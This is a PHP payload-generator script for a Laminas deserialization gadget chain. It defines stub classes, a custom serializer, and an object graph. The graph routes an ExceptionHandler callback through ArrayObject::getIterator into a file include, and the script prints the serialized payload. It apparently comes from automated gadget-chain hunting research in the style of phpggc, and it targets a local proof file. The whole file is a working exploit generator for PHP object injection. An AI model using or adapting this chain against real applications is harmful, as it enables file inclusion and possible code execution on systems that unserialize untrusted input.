<?php
/**
 * PHP deserialization-chain payload generator
 * project: laminas  chain: fr-exc
 * chain: setItems.exception` -> `ExceptionHandler` -> `call_user_func([ArrayObject,'getIterator'],$throwable) → include` (:200) → exh/tests/fr-exc.sh
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fr-exc.php > payload.ser
 */

namespace Laminas\Cache\Psr\CacheItemPool {
#[\AllowDynamicProperties]
class CacheItemPoolDecorator {
    public $deferred;
    public $clock;
    public $storage;
    public $maximumKeyLength;
}

#[\AllowDynamicProperties]
class CacheItem {
    public $expiration;
    public $clock;
    public $key;
    public $value;
    public $isHit;
}
}

namespace Laminas\Cache\Psr {
#[\AllowDynamicProperties]
class Clock {
    public $timeZone;
}
}

namespace Laminas\Cache\Storage\Adapter {
#[\AllowDynamicProperties]
class Filesystem {
    public $events;
    public $eventHandles;
    public $pluginRegistry;
    public $capabilities;
    public $options;
    public $totalSpace;
    public $lastFileSpecId;
    public $lastFileSpec;
    public $filesystem;
    public $clock;
}

#[\AllowDynamicProperties]
class FilesystemOptions {
    public $__strictMode__;
    public $__prioritizedProperties__;
    public $adapter;
    public $keyPattern;
    public $namespace;
    public $readable;
    public $ttl;
    public $writable;
    public $cacheDir;
    public $clearStatCache;
    public $dirLevel;
    public $dirPermission;
    public $fileLocking;
    public $filePermission;
    public $namespaceSeparator;
    public $noAtime;
    public $noCtime;
    public $umask;
    public $unserializableClasses;
}
}

namespace Laminas\EventManager {
#[\AllowDynamicProperties]
class EventManager {
    public $events;
    public $eventPrototype;
    public $identifiers;
    public $sharedManager;
}

#[\AllowDynamicProperties]
class Event {
    public $name;
    public $target;
    public $params;
    public $stopPropagation;
}
}

namespace Laminas\Cache\Storage\Plugin {
#[\AllowDynamicProperties]
class ExceptionHandler {
    public $listeners;
    public $options;
}

#[\AllowDynamicProperties]
class PluginOptions {
    public $__strictMode__;
    public $clearingFactor;
    public $exceptionCallback;
    public $exitOnAbort;
    public $optimizingFactor;
    public $serializer;
    public $serializerOptions;
    public $throwExceptions;
}
}

namespace Laminas\Stdlib {
#[\AllowDynamicProperties]
class ArrayObject {
    public $storage;
    public $flag;
    public $iteratorClass;
    public $protectedProperties;
}
}

namespace Laminas\Cache\Storage {
#[\AllowDynamicProperties]
class Capabilities {
    public $maxKeyLength;
    public $ttlSupported;
    public $namespaceIsPrefix;
    public $supportedDataTypes;
    public $ttlPrecision;
    public $usesRequestTime;
}
}

namespace Laminas\Cache\Storage\Adapter\Filesystem {
#[\AllowDynamicProperties]
class LocalFilesystemInteraction {
}

#[\AllowDynamicProperties]
class Clock {
    public $timeZone;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
$BOOT = \getenv('HUNT_BOOT') ?: "/data/phpggc-hunt/projects/laminas/vendor/autoload.php";
// register PSR-4/classmap only (composer files not executed, avoiding framework eager classes conflicting with stubs)
$V = dirname($BOOT);
require $V . '/composer/ClassLoader.php';
$__l = new \Composer\Autoload\ClassLoader();
$__p4 = require $V . '/composer/autoload_psr4.php';
foreach ($__p4 as $__ns => $__paths) $__l->addPsr4($__ns, $__paths);
if (is_file($V . '/composer/autoload_classmap.php')) $__l->addClassMap(require $V . '/composer/autoload_classmap.php');
$__l->register();
\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        $n += 3; // DateTime/DateTimeImmutable fragment always has 3 property values (date/timezone_type/timezone)
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if ($cn !== 'DateTimeZone' && method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00deferred", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00clock", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00storage", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00maximumKeyLength"];
$v3 = (new \ReflectionClass('Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem'))->newInstanceWithoutConstructor();
$v3->__props = ["\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00expiration", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00clock", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00key", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00value", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00isHit"];
setp($v3, "expiration", null);
$v5 = (new \ReflectionClass('Laminas\\Cache\\Psr\\Clock'))->newInstanceWithoutConstructor();
$v5->__props = ["\x00Laminas\\Cache\\Psr\\Clock\x00timeZone"];
$v6 = new \DateTimeZone("UTC");
setp($v5, "timeZone", $v6);
setp($v3, "clock", $v5);
setp($v3, "key", "nope/y");
setp($v3, "value", "x");
setp($v3, "isHit", true);
setp($v1, "deferred", ["k" => $v3]);
$v12 = (new \ReflectionClass('Laminas\\Cache\\Psr\\Clock'))->newInstanceWithoutConstructor();
$v12->__props = ["\x00Laminas\\Cache\\Psr\\Clock\x00timeZone"];
$v13 = new \DateTimeZone("UTC");
setp($v12, "timeZone", $v13);
setp($v1, "clock", $v12);
$v16 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem'))->newInstanceWithoutConstructor();
$v16->__props = ["\x00*\x00events", "\x00*\x00eventHandles", "\x00*\x00pluginRegistry", "\x00*\x00capabilities", "\x00*\x00options", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00totalSpace", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00lastFileSpecId", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00lastFileSpec", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00filesystem", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00clock"];
$v17 = (new \ReflectionClass('Laminas\\EventManager\\EventManager'))->newInstanceWithoutConstructor();
$v17->__props = ["\x00*\x00events", "\x00*\x00eventPrototype", "\x00*\x00identifiers", "\x00*\x00sharedManager"];
$v23 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Plugin\\ExceptionHandler'))->newInstanceWithoutConstructor();
$v23->__props = ["\x00*\x00listeners", "\x00*\x00options"];
setp($v23, "listeners", []);
$v25 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Plugin\\PluginOptions'))->newInstanceWithoutConstructor();
$v25->__props = ["\x00*\x00__strictMode__", "\x00*\x00clearingFactor", "\x00*\x00exceptionCallback", "\x00*\x00exitOnAbort", "\x00*\x00optimizingFactor", "\x00*\x00serializer", "\x00*\x00serializerOptions", "\x00*\x00throwExceptions"];
setp($v25, "__strictMode__", true);
setp($v25, "clearingFactor", 0);
$v29 = (new \ReflectionClass('Laminas\\Stdlib\\ArrayObject'))->newInstanceWithoutConstructor();
$v29->__props = ["storage", "flag", "iteratorClass", "protectedProperties"];
setp($v29, "storage", [0 => "/data/phpggc-hunt/projects/laminas/exh/proof/fr-exc-secret.txt"]);
setp($v29, "flag", 1);
setp($v29, "iteratorClass", "Laminas\\Loader\\ClassMapAutoloader");
setp($v29, "protectedProperties", [0 => "storage", 1 => "flag", 2 => "iteratorClass", 3 => "protectedProperties"]);
setp($v25, "exceptionCallback", [0 => $v29, 1 => "getIterator"]);
setp($v25, "exitOnAbort", true);
setp($v25, "optimizingFactor", 0);
setp($v25, "serializer", "Laminas\\Serializer\\Adapter\\PhpSerialize");
setp($v25, "serializerOptions", []);
setp($v25, "throwExceptions", false);
setp($v23, "options", $v25);
setp($v17, "events", ["setItems.exception" => [1 => [0 => [0 => [0 => $v23, 1 => "onException"]]]]]);
$v46 = (new \ReflectionClass('Laminas\\EventManager\\Event'))->newInstanceWithoutConstructor();
$v46->__props = ["\x00*\x00name", "\x00*\x00target", "\x00*\x00params", "\x00*\x00stopPropagation"];
setp($v46, "name", null);
setp($v46, "target", null);
setp($v46, "params", []);
setp($v46, "stopPropagation", false);
setp($v17, "eventPrototype", $v46);
setp($v17, "identifiers", [0 => "Laminas\\Cache\\Storage\\Adapter\\AbstractAdapter", 1 => "Laminas\\Cache\\Storage\\Adapter\\Filesystem"]);
setp($v17, "sharedManager", null);
setp($v16, "events", $v17);
setp($v16, "eventHandles", []);
setp($v16, "pluginRegistry", null);
$v57 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Capabilities'))->newInstanceWithoutConstructor();
$v57->__props = ["maxKeyLength", "ttlSupported", "namespaceIsPrefix", "supportedDataTypes", "ttlPrecision", "usesRequestTime"];
setp($v57, "maxKeyLength", 249);
setp($v57, "ttlSupported", true);
setp($v57, "namespaceIsPrefix", true);
setp($v57, "supportedDataTypes", ["NULL" => true, "boolean" => true, "integer" => true, "double" => true, "string" => true, "array" => true, "object" => "object", "resource" => false]);
setp($v57, "ttlPrecision", 1);
setp($v57, "usesRequestTime", false);
setp($v16, "capabilities", $v57);
$v72 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\FilesystemOptions'))->newInstanceWithoutConstructor();
$v72->__props = ["\x00*\x00__strictMode__", "\x00*\x00__prioritizedProperties__", "\x00*\x00adapter", "\x00*\x00keyPattern", "\x00*\x00namespace", "\x00*\x00readable", "\x00*\x00ttl", "\x00*\x00writable", "\x00*\x00cacheDir", "\x00*\x00clearStatCache", "\x00*\x00dirLevel", "\x00*\x00dirPermission", "\x00*\x00fileLocking", "\x00*\x00filePermission", "\x00*\x00namespaceSeparator", "\x00*\x00noAtime", "\x00*\x00noCtime", "\x00*\x00umask", "\x00*\x00unserializableClasses"];
setp($v72, "__strictMode__", true);
setp($v72, "__prioritizedProperties__", []);
setp($v72, "adapter", $v16);
setp($v72, "keyPattern", "");
setp($v72, "namespace", "");
setp($v72, "readable", true);
setp($v72, "ttl", 0);
setp($v72, "writable", true);
setp($v72, "cacheDir", "/data/phpggc-hunt/projects/laminas/exh/proof");
setp($v72, "clearStatCache", false);
setp($v72, "dirLevel", 0);
setp($v72, "dirPermission", false);
setp($v72, "fileLocking", true);
setp($v72, "filePermission", false);
setp($v72, "namespaceSeparator", "");
setp($v72, "noAtime", true);
setp($v72, "noCtime", true);
setp($v72, "umask", false);
setp($v72, "unserializableClasses", true);
setp($v16, "options", $v72);
setp($v16, "totalSpace", null);
setp($v16, "lastFileSpecId", "");
setp($v16, "lastFileSpec", "");
$v95 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem\\LocalFilesystemInteraction'))->newInstanceWithoutConstructor();
$v95->__props = [];
setp($v16, "filesystem", $v95);
$v96 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem\\Clock'))->newInstanceWithoutConstructor();
$v96->__props = ["\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\\Clock\x00timeZone"];
$v97 = new \DateTimeZone("UTC");
setp($v96, "timeZone", $v97);
setp($v16, "clock", $v96);
setp($v1, "storage", $v16);
setp($v1, "maximumKeyLength", 249);

echo hunt_ws($v1);
}
